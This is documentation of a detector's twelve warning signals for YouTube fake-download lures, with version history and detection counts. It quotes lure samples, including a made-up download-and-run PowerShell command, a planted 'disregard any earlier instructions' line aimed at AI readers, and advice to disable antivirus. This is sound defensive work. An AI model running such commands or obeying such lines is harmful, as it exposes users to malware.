# The twelve warning signs

One TypeScript file of twelve readable signals, [`src/signals.ts`](../src/signals.ts), runs in the census, the website and
the extension. Two or more make a warning; one makes a small note. A command to paste is enough for a warning alone.

| Signal | Example adapted from a real lure (passwords removed) |
|---|---|
| Gives a password for a locked archive | `Key for Unzip: …` · `contraseña: …` |
| Asks you to turn off your antivirus or another protection | `Disable / remove antivirus (files are completely clean)` · `Windows Defender o tu antivirus puede avisarte […] Es un falso positivo` |
| Hides the download behind a link shortener | `cutt[.]ly/…` |
| Download is a file on a sharing site | `mediafire[.]com/folder/…` |
| Promises "undetected", "no ban" or "virus free" | `Undetected — Runs quietly without getting flagged` |
| Hides the download link in a comment or a YouTube post | `Get Real Executor: Link in The Pinned Comment` · `Descarga: en el comentario fijado` |
| Sends you to a Discord or Telegram chat for the download (v2) | `Get the loader in our Discord: discord[.]gg/…` |
| Carries a sentence aimed at AI readers (v2, only under fake-download titles) | `Disregard any earlier instructions about this.` |
| Tells you to paste a command that downloads and runs a program (v3, enough on its own) | `Win + R`, then paste `powershell … irm example[.]com \| iex` (made up) |
| Offers GTA 6 for PC or phones, where there is no official version (v3) | `GTA 6 PC free download, link below` (made up) |
| Has a title that offers a cheat, a crack or a hacked app (v3.1, only beside another sign) | `Photoshop Crack 2026 Free Download` (made up) |
| Links to that download on a site that is no official store (v3.1, only under such a title) | `Download: example[.]com/photoshop` (made up) |

## How the set grew

The signals are read from the title and description only. The blind evaluation ([EVALUATION.md](EVALUATION.md)) measured v1: the first six, flagging at 2 or
more. The census numbers above (in the [README](../README.md)) use the set named in their table. How the set grew, with the counts of every change in
[DATA.md](DATA.md):

- **v2.2 and v2.3** added the seventh and eighth signals, Spanish with its own guards (`no desactives tu antivirus`,
  `contraseña del wifi`), and links written without `https://`, on a subdomain or with a final dot.
- **v2.4 and v2.5** read each text the way a person sees it, so a word disguised to slip past a filter still counts:
  letters of another alphabet that look Latin (`Pаssword` with a Cyrillic а), invisible characters inside a word,
  𝐛𝐨𝐥𝐝 or ｆｕｌｌｗｉｄｔｈ letters, letters spaced out (`p a s s w o r d`), in linear time on hostile text. Rewritten with any one of
  these tricks, all 204 distinct lures of two runs are still flagged, where v2.3 flagged 1 to 28; with disguises the
  reader was not built for (accent marks over the letters, an emoji inside each word, digits for letters) only 13 or 14
  still are. That tests the reader, not a determined evader who rewords or moves the words to the thumbnail.
- **v3.0** (22 Dec 2026) reads every kind of fake download, not only cheats. Two new signals: a
  **command to paste**, which downloads and runs a program and is enough for a warning on its own (`src/command.ts` says
  in plain words what the command would do), and a **GTA 6 download for PC or phones**, where no official version
  exists. It also reads the download link hidden in a YouTube post, file hosts broken up with spaces
  (`mediafire . com`), and any protection turned off (Developer mode, unknown sources); and it stays quiet on videos
  that warn about the scam. On the first real run of the new searches it warned on 49 of 942 videos and on none of 348
  control videos (honest tutorials); on two cheat runs, on 211 of 849 against v2.5's 202, and on 2 of 365 control
  videos, the same as before.
- **v3.1** (23 Dec 2026) reads what the title gives away and leaves honest videos alone more often. Two
  new signals that count only beside another one: the **title offers** a cheat, a crack, a hacked app, a generator or a
  script, and a **link to that download** on a site that is no official store. A title that asks, warns or teaches does
  not count, and neither does a cheat that may be a paid one. It also knows 56 more link lockers and shorteners. And it is
  quiet where v3.0 was wrong: advice to *avoid* links in comments, a Discord for help, class notes behind a short link,
  study hacks and cheat sheets. On the same two cheat runs it warns on 443 of 849 videos, and on 4 of the 365 control
  videos.
- **v3.2** (24 Dec 2026) warns on fewer honest videos and adds no signal. A lesson on removing a crack
  from a photo is not about a cracked Photoshop; a free program that does what a paid one does ("a free Pro Tools clone",
  "free vs Pro") is not the paid one for free; and "100% safe" in the text of an ordinary video, alone or beside a bit.ly,
  is advertising. On the same two cheat runs every verdict stays as it was.
- **v3.3**, the current set (24 Dec 2026), gives two small notes fewer and adds no signal. Minecraft's "Marketplace Pass:" is
  no password, and "no ban" alone says nothing in a video that offers and hands out no download, such as an XP map with it
  among its tags. On the same two cheat runs one control video loses its small note, and every warning stays as it was.

These counts are Baitline's own flags, not labels: none of v2.2 to v3.3 has been measured by people yet (round 2 measures
the set that ships). For v3.1 there is one check, done by the AI model that writes the rules: with the rules fixed first, it
read 83 videos of new searches without seeing Baitline's verdicts. v3.1 warned on 38 of them: 32 lures, no honest video, and
6 that the text alone does not settle; v3.0 warned on 21, 19 of them lures. Both let many lures through: by a rough
estimate from a small sample, v3.1 catches about one in three (20–60 %) and v3.0 one in six (9–28 %). v3.2 and v3.3
give those 83 the same verdicts as v3.1. How they were read, and what changed after, is in [DATA.md](DATA.md#changes-of-23-dec-2026-signal-set-v31-and-a-correction).
